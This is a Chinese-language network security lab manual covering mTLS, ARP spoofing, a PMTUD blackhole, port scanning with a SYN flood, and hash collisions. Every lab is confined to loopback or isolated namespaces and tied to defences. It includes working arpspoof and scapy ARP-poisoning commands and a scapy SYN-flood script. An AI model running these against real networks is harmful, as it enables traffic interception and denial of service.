# T5 · 网络安全实验集

> 对应主题：[T5-network-security.md](../knowledge/topics/T5-network-security.md)（覆盖知识点指其 B1 表条目号）。环境准备见 [README.md](README.md)。
>
> **伦理边界（全文件适用）**：所有攻击类实验只在**回环接口（127.0.0.0/8）或 `ip netns` 隔离命名空间**内、且只针对**自建实验服务**演示；对任何非自有网络、设备或服务执行同类操作均属未授权攻击，禁止。每个攻击实验的"判读"节都落到防御侧（机制根源→防御手段），实验目的永远是理解防御。实验后**必须清理**（netns/veth/iptables 规则/后台进程），否则污染后续实验。

## E5.1 · mTLS 双向认证握手观察

- **覆盖知识点**：B1#13（TLS 握手与记录层）、B1#14（mTLS：加密≠认证）、B1#9（CA/X.509 绑定身份-公钥）、B1#10（PKI 信任锚）、B4#11（证书生命周期）。
- **目的**：亲手搭一个迷你 PKI（根 CA+服务器证书+客户端证书），观察 mTLS 双向验证的成功路径与两类典型失败（无客户端证书、客户端不信任 CA）。
- **原理预告**：单向 TLS 只验证服务器；mTLS 让客户端也持证书受验——"先解决双方是谁，再谈机密性"[12]。证书链验证=用信任锚（CA）核验"身份-公钥"绑定；任一环节（链、有效期、SAN）断裂即握手失败。
- **环境**：WSL2 + openssl（系统自带）。无需 root。
- **步骤**：
  1. 建迷你 PKI（或一键 `bash labs/scripts/t5-mtls.sh 9501`）：
     ```bash
     mkdir -p /tmp/t5-pki && cd /tmp/t5-pki
     # 根 CA（信任锚）
     openssl req -x509 -newkey rsa:2048 -nodes -keyout ca.key -out ca.crt -days 1 -subj "/CN=T5 Lab Root CA"
     # 服务器证书：SAN 必须含 127.0.0.1（现代客户端不再回退用 CN 匹配 IP）
     openssl req -new -newkey rsa:2048 -nodes -keyout server.key -out server.csr -subj "/CN=localhost"
     openssl x509 -req -in server.csr -CA ca.crt -CAkey ca.key -CAcreateserial -days 1 -out server.crt \
       -extfile <(printf 'subjectAltName=DNS:localhost,IP:127.0.0.1')
     # 客户端证书（同一 CA 签发）
     openssl req -new -newkey rsa:2048 -nodes -keyout client.key -out client.csr -subj "/CN=t5-client"
     openssl x509 -req -in client.csr -CA ca.crt -CAkey ca.key -CAcreateserial -days 1 -out client.crt
     ```
  2. 终端 A 起 mTLS 服务端（`-Verify` 大写=**要求并验证**客户端证书；小写 `-verify` 只请求不强制）：
     `openssl s_server -accept 9501 -cert server.crt -key server.key -CAfile ca.crt -Verify 1`
  3. 终端 B 用客户端证书连接：`printf 'hello mTLS\n' | openssl s_client -connect 127.0.0.1:9501 -CAfile ca.crt -cert client.crt -key client.key`
  4. 失败样例①：去掉 `-cert/-key` 再连（无客户端证书）；
  5. 失败样例②：保留 `-cert/-key` 但去掉 `-CAfile`（客户端不信任服务端 CA）。
- **预期观察**：
  ```
  用例成功：  New, TLSv1.3 ... / Server certificate: subject=CN=localhost, issuer=CN=T5 Lab Root CA
              Verify return code: 0 (ok)          ← 双向链验证通过；hello mTLS 出现在服务端终端
  失败①：    ... tlsv13 alert certificate required ← 服务端拒绝（mTLS 强制客户端身份）
  失败②：    Verify return code: 20 (unable to get local issuer certificate)
              ← 客户端侧信任锚缺失（恰是"公共 PKI 聊胜于无、理想是私有 PKI"[12] 的直观注脚）
  ```
- **判读与排错**：握手挂起→服务端是否还在运行（`ss -lnt | grep 9501`）；失败②显示 code 19/20/21 分别对应自签链/缺中间证书/域名不匹配——生产 TLS 故障的前三名；若 openssl 3.x 报协议错误→两端口版本差异，脚本已用系统默认。**防御映射**：这一整套"证书链+信任锚+有效期"检查就是 B1#9/#10 的 PKI 工程化身。
- **优化与变体**：Q1：把服务器证书重签为 `-days 0` 立即过期，客户端报什么？（`certificate has expired`——B4#11 的复现）；V：`openssl x509 -in server.crt -noout -text | grep -A1 "Alternative"` 核对 SAN；Q2：用另一个自建 CA 签客户端证书再连，服务端报什么？（`alert bad certificate`——CA 即信任边界）；Q3：为什么零信任偏好"每服务一证书"而不是共享一张？（最小权限+撤销粒度，回看 [12] 第 6 章工作负载身份）。

## E5.2 · ARP 欺骗的 netns 隔离演示〔需扩展环境：netns〕

- **覆盖知识点**：B1#18（ARP 无认证→欺骗/中间人）、B1#20（伪造源）。
- **目的**：在两个网络命名空间+网桥的自建拓扑里，用伪造 ARP 应答毒化受害者 ARP 表，观察"IP 不变、MAC 被换"的劫持瞬间，理解"协议只验内容不验身份"的机制根源。
- **原理预告**：ARP 应答无认证，且 Linux 会用未请求的应答**刷新已存在的表项**——攻击者持续广播"10.5.0.1 is-at <攻击者MAC>"，受害者的流量即被引向攻击者；不开转发=DoS 形态，开转发=中间人形态 [04]。防御（DAI 等）全在交换机侧补认证，协议本身无解 [04]。
- **环境**：WSL2 + root + iproute2；攻击工具二选一：`sudo apt install -y dsniff`（arpspoof）或 `python3-scapy`（手工构造 ARP 帧）。
- **步骤**（一键：`sudo bash labs/scripts/t5-arp-spoof.sh`，含自动清理）：
  1. 搭拓扑：网桥 `br_t5`（root 侧=攻击者 10.5.0.254），两个命名空间 t5-victim(10.5.0.10)、t5-gw(10.5.0.1) 各经 veth 接入：
     ```bash
     sudo ip link add br_t5 type bridge && sudo ip link set br_t5 up && sudo ip addr add 10.5.0.254/24 dev br_t5
     sudo ip netns add t5-victim && sudo ip netns add t5-gw
     sudo ip link add v1 type veth peer name v1b && sudo ip link set v1b master br_t5
     sudo ip link set v1b up && sudo ip link set v1 netns t5-victim
     sudo ip netns exec t5-victim ip addr add 10.5.0.10/24 dev v1 && sudo ip netns exec t5-victim ip link set v1 up
     # （t5-gw 同款：v2/v2b、10.5.0.1，并把两个 ns 的 lo 置 up）
     ```
  2. 基线：`sudo ip netns exec t5-victim ping -c1 10.5.0.1` 后 `sudo ip netns exec t5-victim ip neigh`——记下 10.5.0.1 的**网关真实 MAC**。
  3. 毒化（arpspoof）：`sudo arpspoof -i br_t5 -t 10.5.0.10 10.5.0.1`（对受害者谎称自己是网关）；或 scapy 手工帧：
     ```bash
     sudo python3 - <<'EOF'
     from scapy.all import Ether, ARP, sendp, get_if_hwaddr
     import time
     me = get_if_hwaddr("br_t5")
     pkt = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(op=2, hwsrc=me, psrc="10.5.0.1", pdst="10.5.0.10")
     for _ in range(10):
         sendp(pkt, iface="br_t5", verbose=0); time.sleep(1)   # 持续刷新=毒化
     EOF
     ```
  4. 再看受害者 ARP 表与连通性：`sudo ip netns exec t5-victim ip neigh`；对照 root 是否 `net.ipv4.ip_forward=1` 各 ping 一次。
  5. 清理：`sudo ip netns del t5-victim 2>/dev/null; sudo ip netns del t5-gw 2>/dev/null; sudo ip link del br_t5`（`ip netns del` 一次只接受一个 NAME，两个名字连写会导致 t5-gw 残留）。
- **预期观察**：毒化后 `ip neigh` 中 10.5.0.1 的 lladdr 变成**网桥（攻击者）MAC**；未开转发时受害者 ping 网关**中断**（DoS 形态），开启 `ip_forward` 后 ping 恢复但 `tcpdump -ni br_t5` 可见 ICMP 包实际到达攻击者接口（MITM 形态）。
- **判读与排错**：表项不变→Linux 对**全新**表项默认忽略未请求单播应答，先 ping 一次建立表项再毒化（脚本已按此顺序）；**形态 B ping 仍不通→查 root 的 `iptables -S FORWARD`：policy DROP（Docker/Tailscale 共存环境常见）会丢弃攻击者的转发包，包死在 netfilter hook 而非网桥/路由——为实验网桥插 `-I FORWARD -i br_t5 -o br_t5 -j ACCEPT`（脚本已内置，与 E5.3 是同一个坑）**；MITM 流量中途"自愈"绕开攻击者→同网段同接口转发会触发 ICMP redirect，需 `all` 与接口**两级** `send_redirects=0`（只关单级 2026-09-26 实测无效）+ 受害者 `accept_redirects=0`；WSL2 建桥受限（罕见，见 NAT/镜像模式差异）→改用"两个 netns 直连 veth + root 作中继"的最小变体；arpspoof 与 scapy 都缺→先安装其一。**防御映射**：机制根源是"应答无认证"[04]，工程对策=交换机 DAI/端口绑定 MAC〔延伸〕；架构级答案是 [12]"所有网络流先认证再处理"（mTLS 让 MAC 劫持者拿不到有效身份）。
- **优化与变体**：Q1：为什么攻击者必须**周期重发**？（表项有生存期且可能被真网关的流量"纠正"——毒化是持续对抗）；Q2：对受害者谎称自己是**另一台主机**（10.5.0.10 的对端）而非网关，劫持还成立吗？（成立——任何下一跳皆可冒充，网关只是收益最大）；V：`sudo tcpdump -ni br_t5 arp` 看伪造 is-at 应答的节奏；Q3：IPv6 侧同样的攻击叫什么？（ND/RA 欺骗——NDP 与 ARP 同样无认证〔延伸：SEND/RA Guard〕）。

## E5.3 · 防火墙制造 PMTUD 黑洞复现

- **覆盖知识点**：B1#19（封 ICMP type3/code4 → 小包通大包卡）。
- **目的**：复现经典生产故障"小包通、大包卡"：路径上存在窄 MTU 且 ICMP frag-needed 被防火墙吞掉时，DF 大包永久丢失且发送端毫无诊断信息。
- **原理预告**：PMTUD 依赖路由器回 ICMP "fragmentation needed, DF set"（type 3 code 4）告知发送端降 MTU [04]；防火墙"一刀切封 ICMP"切断这条反馈回路→黑洞 [04]。**窄口必须是转发出口**（路由器在转发时发现 DF 包大于出接口 MTU 才回 ICMP）——直连对端 veth 的小 MTU 不触发 PMTUD，这是本实验最重要的拓扑教训。
- **环境**：WSL2 + root + iproute2 + iptables（一键：`sudo bash labs/scripts/t5-pmtud-blackhole.sh`，含自动清理）。
- **步骤**：
  1. 拓扑：两个 netns 经 root 路由器互连，窄口在 root 的**转发出口** b0（MTU 1400）：
     ```bash
     # t5-a(10.6.1.2) --a0(10.6.1.1,root) / b0(10.6.2.1,MTU 1400)-- t5-b(10.6.2.2)
     sudo ip netns add t5-a && sudo ip netns add t5-b
     sudo ip link add a0 type veth peer name a1 && sudo ip link add b0 type veth peer name b1
     sudo ip addr add 10.6.1.1/24 dev a0 && sudo ip link set a0 up
     sudo ip addr add 10.6.2.1/24 dev b0 && sudo ip link set b0 up && sudo ip link set b0 mtu 1400
     # a1/b1 分别移入两个 ns 并配 10.6.1.2 / 10.6.2.2，各配 default via 网关，root 开 ip_forward
     ```
     WSL2 常带 Docker 的 `FORWARD DROP` 策略——为实验网段插两条 ACCEPT（脚本已内置并自动撤销）。
  2. 基线小包：`ip netns exec t5-a ping -c1 -M do -s 1372 10.6.2.2`（1400B 恰过窄口）→ 通。
  3. 基线大包：`-s 1400`（1428>1400）→ ping 打印 `From 10.6.1.1 ... Frag needed and DF set (mtu = 1400)`——反馈回路健在。
  4. 旁路 `ip netns exec t5-a tcpdump -ni a1 icmp` 佐证 type 3/code 4 报文。
  5. **制造黑洞**：发送端 `ip netns exec t5-a iptables -A INPUT -p icmp --icmp-type fragmentation-needed -j DROP`，并 `ip netns exec t5-a ip route flush cache` 清掉阶段 3 学到的 PMTU；重复小/大包。
  6. 清理：删规则/删 netns（脚本 trap 已做）。
- **预期观察**：加规则后——小包（1372）依旧 0% 丢；大包（1400, DF）**无任何提示、100% 超时**；tcpdump 侧：阶段 3 有 ICMP 3/4、黑洞阶段消失（被发送端 INPUT 链吞掉）。
- **判读与排错**：若阶段 3 看不到 frag-needed→窄口装反了（在直连对端而非转发出口上）；若黑洞阶段大包显示 `local error: Message too long`/+errors→忘了 `ip route flush cache`——发送端已把阶段 3 学到的 PMTU 1400 缓存进路由，大包被**本地**直接拒绝（这本身是 PMTUD 知识点：学到的 PMTU 缓存在路由表，`ip route get 10.6.2.2` 可见 `mtu 1400` 锁定）；**排错口诀**（[04]）：小包通大包死=查 PMTU，`ping -M do -s` 从 1472 向下二分夹出路径 MTU。**防御映射**：修防火墙（放行 frag-needed）永远优先于调大应用层重试。
- **优化与变体**：Q1：黑洞下 TCP 表现为什么常是"连接建立成功、发数据即挂起"？（握手是小包、数据才触窄口——正是主题 B2 排错路径的架构来源）；Q2：把窄口从 b0 挪到 a0，故障还复现吗？（方向性验证：ICMP 由哪个方向的转发出口产生）；V：黑洞期间 `ip netns exec t5-a ip route get 10.6.2.2` 对比有无 PMTU 锁定；Q3：`ip route flush cache` 前后行为差异说明了什么？（PMTU 是逐目的地缓存的软状态）；〔延伸〕生产修复对照：MSS clamping（`iptables --clamp-mss-to-pmtu`）。

## E5.4 · 端口扫描行为与 SYN cookie 观察

- **覆盖知识点**：B1#21（SYN 洪水→SYN Cookie；序号注入→ISN 随机化）、T1·B1#3（队列满 SYN 被丢）。
- **目的**：对照 nmap 半开扫描（-sS）与全连接扫描（-sT）的报文差异；再用 netns 隔离拓扑的伪造 SYN 洪泛触发服务端 SYN cookie，把"半连接攻击+无状态防御"看进计数器。
- **原理预告**：半开扫描发 SYN 收到 SYN/ACK 即 RST，不留连接记录；SYN 洪水用伪造源 SYN 占满半连接队列（T1·B1#3：队列满=丢新 SYN）；SYN Cookie 把连接状态编码进 SYN/ACK 的 ISN，回执 ACK 时反解复原——不占内存即可扛洪水 [04]。
- **环境**：WSL2 + root + nmap + python3-scapy（`sudo apt install -y nmap python3-scapy`；一键：`sudo bash labs/scripts/t5-synscan.sh`，含自动恢复/清理）。
- **步骤**：
  1. 起靶标：`python3 -m http.server 9601 --bind 0.0.0.0 &`（9602 关闭作对照）；旁路 `sudo tcpdump -ni lo 'tcp port 9601 or tcp port 9602'`。
  2. 半开：`sudo nmap -sS -p 9601,9602 127.0.0.1`；全连接：`nmap -sT -p 9601,9602 127.0.0.1`。
  3. 记基线计数：`netstat -s | grep -i "SYN cookies"`（精简镜像无 netstat 用 `nstat -az | grep -i syncookie`）。
  4. 洪泛（**netns 隔离**：源=t5-f/10.7.0.2，监听=root；ns 内丢回程 RST 让半连接滞留；临时把 `tcp_max_syn_backlog` 降为 128——退出自动恢复）：
     ```bash
     sudo ip netns add t5-f && sudo ip link add f0 type veth peer name f1
     sudo ip addr add 10.7.0.1/24 dev f0 && sudo ip link set f0 up
     sudo ip link set f1 netns t5-f && sudo ip netns exec t5-f ip addr add 10.7.0.2/24 dev f1
     sudo ip netns exec t5-f ip link set f1 up && sudo ip netns exec t5-f ip link set lo up
     sudo ip netns exec t5-f iptables -A OUTPUT -p tcp --tcp-flags RST RST --dport 9601 -j DROP
     sudo sysctl -w net.ipv4.tcp_max_syn_backlog=128
     sudo ip netns exec t5-f python3 - <<'EOF'   # 300 个不完成握手的 SYN（批量发送）
     from scapy.all import IP, TCP, send
     import random
     send([IP(src="10.7.0.2", dst="10.7.0.1") /
           TCP(sport=random.randint(1024, 65535), dport=9601, flags="S",
               seq=random.randint(1, 2**31)) for _ in range(300)], verbose=0)
     EOF
     ```
  5. 立即观察：`ss -tan state syn-recv | grep 9601` 与 cookie 计数（条目数十秒后超时清理，动作要快）。
  6. 清理：删规则、恢复 sysctl、删 netns（脚本 trap 已做）。
- **预期观察**：nmap 两种扫描都报 9601 open / 9602 closed，但 tcpdump 尾巴不同——`-sS` 开放端口收 `S → S. → R`（不做第三拍 ACK），`-sT` 完整 `S → S. → . → F.`；洪泛后 **SyncookiesSent 增长到洪泛量级**（实测 300 个 SYN → +295），syn-recv 残留约等于队列上限的条目来自 10.7.0.2。
- **判读与排错**：**不要在回环上直接注入本地源 SYN**——内核 martian 检查会静默丢弃（tcpdump 看得到、协议栈不处理），这是本实验最大的坑，洪泛必须走 netns veth 的非本地源；scapy 逐包 `send()` 很慢（~10pps），必须构造列表批量发送（~600pps）；计数不动→洪泛量加倍。**防御映射**：SYN Cookie 是"把状态编码进 ISN"[04] 而非加大队列——对照 T1·B1#3 队列满丢 SYN 的旧行为；ISN 随机化（RFC 6528）防的是另一类攻击（序号猜测注入）。
- **优化与变体**：Q1：`-sS` 比 `-sT` 隐蔽在哪？（多数应用日志只记完整连接）；Q2：洪泛源为什么要在 ns 内还要丢回程 RST？（SYN/ACK 到 ns 内 closed 端口会秒回 RST 清掉半连接——丢掉它状态才滞留，这正是真实洪水用不可路由源的效果）；V：`sysctl net.ipv4.tcp_syncookies`（现代 Linux 默认 1）〔延伸：syncookies 代价是不协商部分 TCP 选项〕；Q3：cookie 模式下攻击者能否完成握手？（不能——伪造源收不到 SYN/ACK，更给不出编码正确的 ACK）。

## E5.5 · 哈希长度与碰撞直觉

- **覆盖知识点**：B1#3（三级强度口径：已破/弱化/现行）、B1#4（生日攻击：n 位摘要强度仅 n/2 位）、B1#5（散列在完整性阶梯的位置）。
- **目的**：用 md5/sha1/sha256 对照建立"摘要长度"的直觉；用截断摘要的暴力碰撞实验验证生日界 2^(n/2)；复述 MD5 已碰撞的警示案例，把"判级看碰撞可否实际制造"变成肌肉记忆。
- **原理预告**：散列把任意长输入压成定长指纹、雪崩效应让 1 bit 输入差异导致摘要全变 [01]；生日攻击把抗碰撞强度砍半到 n/2 位 [01]；MD5 的 2004 碰撞是**构造算法**击穿而非暴力穷举——所以判级依据是"是否可实际制造"（已破/弱化/现行三级）[01 修正]。
- **环境**：WSL2 + coreutils + python3（无需 root；一键：`bash labs/scripts/t5-hash-coll.sh`）。
- **步骤**：
  1. 长度对照：`printf 'hello' | md5sum` / `sha1sum` / `sha256sum`——数十六进制字符数（32/40/64=128/160/256 bit）。
  2. 雪崩：`printf 'hellp' | sha256sum` 与 `hello` 的对比——无任何前缀延续性。
  3. 定长性：对 `/dev/null`、`/etc/hostname`、1MB 随机文件分别 sha256sum——输入差 6 个数量级，摘要长度不变。
  4. 生日碰撞直觉（截断摘要暴力碰撞，+4bit 看代价翻几倍）：
     ```python
     import hashlib, time
     def first_collision(bits):
         seen, i, t0 = {}, 0, time.perf_counter()
         while True:
             t = hashlib.sha256(str(i).encode()).digest()[:bits // 8]
             if t in seen and seen[t] != i:
                 return i, time.perf_counter() - t0
             seen[t] = i; i += 1
     for bits in (16, 20, 24):
         n, dt = first_collision(bits)
         print(f"{bits}-bit 截断：{n} 次哈希后碰撞，耗时 {dt:.3f}s（理论量级 ~2^{bits//2}）")
     ```
  5. 警示案例复述（理解用，不必复现）：MD5 2004 年被公开演示碰撞（王小云团队）→判"已破"仅遗留兼容；〔延伸〕2008 年研究者用 chosen-prefix 碰撞伪造出假冒 CA 的中间证书（"MD5 considered harmful today"）、2012 年 Flame 恶意软件利用 MD5 伪造微软代码签名证书——两条链都是"仍在用 MD5 的系统"付出的真实代价。
- **预期观察**：三算法摘要长度 32/40/64 字符；截断碰撞次数约 300+/1300+/5000+——**每加 4 bit 截断，代价约 ×4**（√16），与 2^(n/2) 生日界吻合；按 24bit 的实测速率外推 128bit 需 2^64 次量级——暴力不可行，但 MD5 仍被判"已破"，因为碰撞是构造出来的。
- **判读与排错**：碰撞次数与理论值差 2-3 倍属正常（随机变量方差大，多跑几轮看量级）；`/dev/null` 的 md5 应为 `d41d8cd9...`（空输入经典值，可作工具自检）；**防御映射**：新设计一律 SHA-256 起；见到 MD5/SHA-1 先过三级口径再谈用途。
- **优化与变体**：Q1：为什么每 +4bit 代价 ×4 而不是 ×16？（生日界是 2^(n/2)，指数减半）；Q2：散列 vs HMAC 差在哪一步？（HMAC 带密钥=鉴权+完整，散列只证"内容没变"——B1#5 阶梯）；V：`openssl dgst -sha256 /etc/hostname` 与 sha256sum 应完全一致（跨工具一致性=算法规范化的意义）；Q3：为什么"摘要长"不等于"安全"？（判级看碰撞可否实际制造——长度只给暴力上界）。

---

## 实验与知识点的对齐总结

| 实验 | 覆盖 B1 条目 | 隔离环境 |
|---|---|---|
| E5.1 | #9 #10 #13 #14 + B4#11 | 回环 127.0.0.1 |
| E5.2 | #18 #20 | ip netns ×2 + 网桥 |
| E5.3 | #19 | ip netns ×2 + root 路由 |
| E5.4 | #21 + T1·B1#3 | 扫描在回环；洪泛在 ip netns + veth |
| E5.5 | #3 #4 #5 | 无网络 |

未覆盖条目：#1/2/11/12（五大断言/威胁模型/MFA 谱系——记忆型，用 [12] 第 1-2 章复习）；#15-17（IPsec/SPA——需多站点网关或 SDP 控制器〔需扩展环境〕）；#22（DNS 投毒/无线/防火墙——投毒需递归服务器视角，无线需真实 AP）；#23-30（零信任架构类——PDP/PEP/信任算法属架构设计型，建议按 [12] 第 9 章路线图做纸面设计练习）；#31/32（LN 罚没——需 Bitcoin Regtest 测试链环境，见 [14] 配套 Docker 实验环境，超出本 WSL2 网络实验范围）。以上均已在主题文件标注衔接去向。
